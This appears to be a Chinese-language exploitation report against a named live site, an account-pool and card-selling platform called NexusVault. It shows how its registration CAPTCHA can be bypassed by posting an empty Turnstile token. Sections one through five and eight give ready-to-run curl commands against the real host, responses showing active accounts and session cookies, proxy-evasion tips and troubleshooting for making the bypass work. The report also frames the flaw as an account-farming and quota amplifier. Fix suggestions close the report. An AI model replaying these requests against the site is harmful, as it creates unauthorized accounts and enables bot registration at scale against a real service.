# py.nerver.cc（NexusVault 号池台）注册人机校验生产环境失效：空 site_key + test_validate control=true，空 token 直接建号

## 前置
- 目标为 NexusVault 自营号池/发卡台：Caddy HTTP/2 前置（`via: 1.1 Caddy`）→ Express（`x-powered-by: Express`），API 前缀 `/api/*`，会话 Cookie 名 `nv_session`
- 零账号 / 零 Cookie / 零 Authorization，**也不需要真实 Turnstile token**（这正是缺陷所在）
- 必须 `--noproxy '*'` 直连（平台 mitm 代理会改写响应 → 假阴性）
- 串行 ≥1.7s；注册成功的账号自动分配 `referral_code`，具完整交易台身份
- 口令需 ≥8 位（前端契约 `C.length>=8`，后端一致）

## 一、配置层自证（决定性之一）

```bash
H='https://py.nerver.cc'
curl -sS -k --noproxy '*' -A "$ARTEX_UA" "$H/api/auth/challenge-config" -w '\n[%{http_code}]\n'
```

实测：

```
HTTP/2 200
{"provider":"turnstile","site_key":"","test_validate control":true}
```

判读：
- `site_key` 为空串 ⇒ 前端 Turnstile widget 根本无法渲染出有效 challenge（拿不到 token 是**设计如此**，不是环境问题）
- `test_validate control:true` ⇒ 服务端**显式开启测试旁路**，生产环境带病上线

## 二、服务端实际采信（决定性之二）

```bash
curl -sS -k --noproxy '*' -c ck1.txt \
  -H 'Content-Type: application/json' -X POST \
  -d '{"username":"zzprobe0001aa","password":"<PROBE_PASS>","turnstile_token":""}' \
  "$H/api/register"
```

实测：

```json
HTTP/2 200
{"user":{"id":"<uuid>","username":"zzprobe0001aa","role":"member","display_name":"zzprobe0001aa",
 "balance_cents":0,"frozen_balance_cents":0,"available_balance_cents":0,
 "referral_code":"RV-XXXX-XXXX","referred_by":null,
 "payout_wechat_image_url":null,"payout_alipay_image_url":null,"status":"active"}}
set-cookie: nv_session=<REDACTED>; Max-Age=2592000; Path=/; HttpOnly; Secure; SameSite=Lax
```

即：`turnstile_token:""` 未被拒，账号当场建成（`role=member`、`status=active`）并**直接下发可用会话**。

## 三、会话可用性复核（排除「注册了也用不了」）

```bash
curl -sS -k --noproxy '*' -b ck1.txt "$H/api/me" -w '\n[%{http_code}]\n'
```

期望 200，返回同一 `id`、`status=active`、`balance_cents:0` ⇒ 会话真实有效，可直接用于全部 member 鉴权面。

## 四、重复性（非偶发）

换一个从未出现的用户名，同样空 token 再发一次：

```bash
curl -sS -k --noproxy '*' -c ck2.txt \
  -H 'Content-Type: application/json' -X POST \
  -d '{"username":"zzprobe0009bb","password":"<PROBE_PASS>","turnstile_token":""}' \
  "$H/api/register"
```

实测 2/2 均 200 + 下发 `nv_session`，两次响应 body 长度同为 335B（仅 `id`/`username`/`referral_code` 不同）。

## 五、前端契约旁证（离线，无需发包）

从首页枚举 `/assets/index-*.js`（本例 284547B）后可见：

- 配置拉取：`ve.challengeConfig().then($=>q($)).catch(()=>q({site_key:"",test_validate control:!0}))`
  ⇒ 前端内置「拿不到配置就用空 site_key + 测试旁路」兜底
- 注册提交体：`{username, password, turnstile_token}`
- 校验仅 `G=y.trim() && C.length>=8 && M && !L`（token 非空 + 口令≥8 位）

即前后端**同时**按「无真实人机校验」设计，不是单点配置失误。

```bash
curl -sS -k --noproxy '*' "$H/" -o idx.html
JS=$(grep -oE '/assets/index-[A-Za-z0-9_-]+\.js' idx.html | head -1)
curl -sS -k --noproxy '*' "$H$JS" -o app.js
grep -oE 'challengeConfig[^;]{0,90}' app.js
grep -oE 'turnstile_token[^,}]{0,40}' app.js
```

## 六、判据汇总

| 观测 | 结论 |
|---|---|
| `challenge-config` → `site_key:""` + `test_validate control:true` | 人机校验在生产未装配，测试旁路开启 |
| 空 `turnstile_token` POST `/api/register` → 200 + `Set-Cookie: nv_session` | 服务端未做 siteverify，缺陷成立 |
| 两发不同用户名均 200 | 非偶发 |
| Cookie 打 `/api/me` → 200 `status=active` | 会话可用，不是「注册了也用不了」 |
| 空 token 注册回 400/403 带校验失败文案 | **证伪**，本结论不成立 |

## 七、边界（如实，不夸大）

- 新注册账号 `balance_cents` 恒为 0，**无初始赠送** ⇒ 单纯注册不构成零成本入金，不能直接换到兑换凭证。
- 该平台按账号维度计量业务配额（每账号建单数上限、推荐返利等），注册面失效构成号池/交易台的**账号农场与配额放大器**；此机理成立，但「绕过每账号建单上限」本轮未实测，按未证实处理。
- 本轮只建 2 个账号即停，未做规模验证（避免污染目标与触发风控）。

## 八、失败时的常见原因

1. **走代理**：`curl: (35) SSL_connect` 或响应被改写 → 全部请求加 `--noproxy '*'`；Python 用 `trust_env=False` 且 `proxies={}`。
2. **漏 `Content-Type: application/json`**：后端按 JSON 解析，缺头易 400，误判成「有校验」。
3. **用户名重复**：换随机后缀（时间戳 + 随机串），否则 4xx 会掩盖真结论。
4. **把空 site_key 当「还没配置好、以后再测」**：必须继续用空 token 直接打 `/api/register` 才能定性——配置缺失 ≠ 服务端不校验。
5. **抄死前端 hash**：`/assets/index-<hash>.js` 随构建轮换，必须先 GET 首页再枚举。
6. **口令过短**：<8 位会被前端/后端拦，看起来像校验生效。

## 九、修复建议

- 生产启动时强校验：`site_key` 非空且 `test_validate control=false`，否则拒绝启动
- `/api/register` 必须服务端调用 Turnstile `siteverify`，`turnstile_token` 为空直接 400，禁止「配置缺失即放行」的降级分支
- 注册限流按 IP + 设备指纹 + 邮箱/手机号多维度，并对同源批量建号做告警
- 前端去掉 `catch(()=>q({site_key:"",test_validate control:!0}))` 兜底